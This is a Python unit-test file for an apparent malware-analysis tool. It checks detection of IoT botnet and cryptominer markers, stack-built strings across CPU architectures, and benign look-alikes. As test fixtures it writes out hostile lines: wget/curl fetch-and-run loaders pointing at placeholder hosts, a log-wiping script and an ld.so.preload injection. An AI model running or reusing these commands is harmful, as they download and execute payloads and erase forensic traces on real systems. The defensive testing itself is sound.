# SPDX-License-Identifier: GPL-2.0-or-later
# Copyright (C) 2026 The LanPulse authors
"""Reading whole programs, strings built on the stack, newer families, and look-alikes that must stay quiet.
Every sample is a header plus text or a few instructions: nothing here can run."""
import os
import struct
import sys
import time
import unittest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

import honeyanalysis as H  # noqa: E402
import staticlook as S  # noqa: E402

FILLER = b"\x00".join(b"runtime.symbol_%05d.func" % i for i in range(3000))   # what a real program starts with


def elf(machine=62, body=b"", big=False):
    e = ">" if big else "<"
    head = b"\x7fELF" + bytes([1, 2 if big else 1, 1]) + b"\x00" * 9
    head += struct.pack(e + "HHIIIIIHHHHHH", 2, machine, 1, 0x8000, 52, 0, 0, 52, 32, 0, 40, 0, 0)
    return head + b"\x00" * 64 + body + b"\x00" * 64


def deep(*strings, machine=62):
    return elf(machine, FILLER + b"\x00" + b"\x00".join(s.encode() for s in strings))


def arm(text):          # mov r0, #c / strb r0, [sp, #i]
    return b"".join(struct.pack("<II", 0xE3A00000 | c, 0xE5CD0000 | i) for i, c in enumerate(text + b"\x00"))


def mips(text):         # addiu v0, zero, c / sb v0, i(sp)
    return b"".join(struct.pack(">II", 0x24020000 | c, 0xA3A20000 | i) for i, c in enumerate(text + b"\x00"))


def ppc(text):          # li r3, c / stb r3, i(r1)
    return b"".join(struct.pack(">II", 0x38600000 | c, 0x98610000 | i) for i, c in enumerate(text + b"\x00"))


def a64(text):          # mov w8, #c / strb w8, [sp, #i]
    return b"".join(struct.pack("<II", 0x52800008 | c << 5, 0x390003E8 | i << 10) for i, c in enumerate(text + b"\x00"))


def x86(text):          # mov byte [esp+i], c
    return b"".join(b"\xc6\x44\x24" + bytes([i, c]) for i, c in enumerate(text + b"\x00"))


BUILDERS = {"arm": (40, arm, False), "mips": (8, mips, True), "ppc": (20, ppc, True), "aarch64": (183, a64, False), "x86-64": (62, x86, False)}


class WholeProgram(unittest.TestCase):
    def test_markers_after_the_first_400_strings_are_found(self):
        for want, strings in {
            "Cryptocurrency miner": ["XMRig 6.22.2", "donate-level", "stratum+tcp://"],
            "Gafgyt / Bashlite-style botnet": ["GETLOCALIP", "SCANNER ON", "HTTPFLOOD"],
            "Mozi P2P IoT botnet": ["dht.transmissionbt.com:6881", "/bin/busybox", "/usr/networks"],
        }.items():
            with self.subTest(want):
                a = H.analyze_sample(deep(*strings))
                self.assertIn(want, a["families"])
                self.assertGreaterEqual(a["score"], 60)
                self.assertTrue(set(strings) & set(a["strings"][:10]), "the marker must be listed first")

    def test_deep_exploit_and_c2_address(self):
        a = H.analyze_sample(deep("POST /ctrlt/DeviceUpgrade_1 HTTP/1.1", "http://198.51.100.7/bins.sh", machine=8))
        self.assertIn("iot-exploit", a["tags"])
        self.assertIn("http://198.51.100.7/bins.sh", [u["value"] for u in a["iocs"]["urls"]])

    def test_numbers_that_only_look_like_addresses_are_not_indicators(self):
        a = H.analyze_sample(deep("2.5.29.15", "version 8.44.12.3", "github.com/foo/bar.go"))
        self.assertEqual(a["iocs"]["ips"], [])
        self.assertEqual(a["families"], [])


class StackStrings(unittest.TestCase):
    def test_every_cpu(self):
        for name, (machine, build, big) in BUILDERS.items():
            with self.subTest(name):
                code = build(b"/dev/watchdog") + build(b"TSource Engine Query") + build(b"cnc.bot-example.net")
                data = elf(machine, b"\x00" * 4 + code, big)
                self.assertEqual(S.stack_strings(data)["strings"], ["/dev/watchdog", "TSource Engine Query", "cnc.bot-example.net"])
                a = H.analyze_sample(data)
                self.assertIn("Mirai-style IoT botnet", a["families"])
                self.assertIn("cnc.bot-example.net", [d["value"] for d in a["iocs"]["domains"]])

    def test_xored_stack_strings(self):
        words = (b"/proc/net/tcp", b"/dev/watchdog", b"password", b"support", b"default")
        code = b"".join(arm(bytes(c ^ 0x54 for c in w)) for w in words)
        a = H.analyze_sample(elf(40, code))
        self.assertIn("Mirai-style IoT botnet", a["families"])
        self.assertIn("built on the stack", a["xor_tables"][0]["how"])

    def test_overlapping_eight_byte_stores_are_one_string(self):
        text = b"cnc.example.net/x.sh"                      # 20 bytes: stores at 0, 8 and 12, as compilers write it
        code = b"".join(b"\x48\xb8" + text[o:o + 8] + b"\x48\x89\x44\x24" + bytes([o]) for o in (0, 8, 12))
        self.assertEqual(S.stack_strings(elf(62, code))["strings"], [text.decode()])

    def test_ordinary_program_and_damaged_input(self):
        a = H.analyze_sample(elf(40, arm(b"/proc/self/maps") + arm(b"localhost")))
        self.assertEqual((a["families"], a["score"]), ([], 40))
        for junk in (b"", b"\x7fELF", b"\x7fELF" + b"\xff" * 61, elf(40, b"\x01\x02\x03")):
            S.stack_strings(junk)


class NewerFamilies(unittest.TestCase):
    def test_named(self):
        for want, strings in {
            "Kaiji / Chaos (Ares) DDoS bot": ["main.Ares_L3_Raw", "/etc/id.services.conf"],
            "P2PInfect Redis worm": ["GET /linux_sign", "SLAVEOF", ".lib/libs.so.1"],
            "Sysrv mining worm": ["hello/src/exp.Run", "/tmp/network01"],
            "RapperBot IoT botnet": ["SSH-2.0-HELLOWORLD"],
            "AISURU / AIRASHI botnet": ["PJbiNbbeasddDfsc"],
            "perfctl cryptominer": ["/tmp/.xdiag/vei", "AAZHDE"],
            "Prometei botnet": ["/usr/sbin/uplugplay"],
            "PumaBot SSH botnet": ["X-API-KEY: jieruidashabi"],
            "Go-based DDoS botnet (Botnet/Bot)": ["Botnet_Methods.PPSRawFlood"],
        }.items():
            with self.subTest(want):
                a = H.analyze_sample(deep(*strings))
                self.assertEqual(a["families"], [want])
                self.assertTrue(any(strings[0] in e["explanation"] for e in a["score_evidence"]))

    def test_cleanup_script_is_not_the_malware(self):
        a = H.analyze_sample(b"#!/bin/bash\npkill -9 perfcc\nrm -rf /tmp/.xdiag /usr/bin/wizlmsh\n")
        self.assertEqual(a["families"], [])

    def test_system_files_that_name_ld_so_preload_or_iceauthority(self):
        self.assertEqual(H.analyze_sample(deep("/etc/ld.so.preload", ".ICEauthority"))["families"], [])
        self.assertIn("Mining dropper / cleaner script",
                      H.analyze_sample(b"#!/bin/sh\necho /tmp/x.so > /etc/ld.so.preload\n")["families"])


class Scripts(unittest.TestCase):
    ARTICLE = ("RapperBot is a botnet that spreads over SSH and Telnet.\n"
               "The loader typically runs: cd /tmp; wget http://x/bins/mirai.arm7; chmod 777 mirai.arm7; ./mirai.arm7.\n"
               "It then adds a root account called suhelper to the system.\n")

    def test_article_is_not_scored_as_what_it_describes(self):
        a = H.analyze_sample(self.ARTICLE.encode())
        self.assertEqual((a["families"], a["tags"], a["score"]), ([], [], 0))

    def test_prose_does_not_shield_commands(self):
        for extra in ("wget http://198.51.100.7/x -O /tmp/x\n", "Then you should get it with this; wget http://198.51.100.7/x\n",
                      "Then you should run it with this; curl http://x/a | sh\n"):
            with self.subTest(extra):
                self.assertGreater(H.analyze_sample((self.ARTICLE + extra).encode())["score"], 20)
        self.assertGreater(H.analyze_sample(("#!/bin/sh\n" + self.ARTICLE).encode())["score"], 20)

    INSTALL = ("#!/bin/bash\ncurl -fsSLO https://github.com/{0}/{0}/releases/download/v1/{0}.tar.gz\ntar xzf {0}.tar.gz\n"
               "install -m 0755 {0} /usr/local/bin/\nuseradd -rs /bin/false svc\n"
               "cp x.service /etc/systemd/system/x.service\nsystemctl enable --now x\n")

    def test_small_installer(self):
        self.assertLessEqual(H.analyze_sample(self.INSTALL.format("node_exporter").encode())["score"], 20)
        self.assertGreaterEqual(H.analyze_sample(self.INSTALL.format("xmrig").encode())["score"], 50)

    def test_log_wiper_and_image_preparation(self):
        wipe = "#!/bin/sh\nhistory -c\nrm -rf /var/log/wtmp /var/log/lastlog\n"
        self.assertGreaterEqual(H.analyze_sample(wipe.encode())["score"], 60)
        self.assertLess(H.analyze_sample((wipe + "rm -f /etc/ssh/ssh_host_*\n").encode())["score"], 40)

    def test_long_lines_stay_fast(self):
        for s in ("wget " * 12000 + "}", "useradd -r " * 20000):
            t = time.time()
            H.analyze_sample(("#!/bin/sh\n" + s).encode())
            self.assertLess(time.time() - t, 6)


if __name__ == "__main__":
    unittest.main()
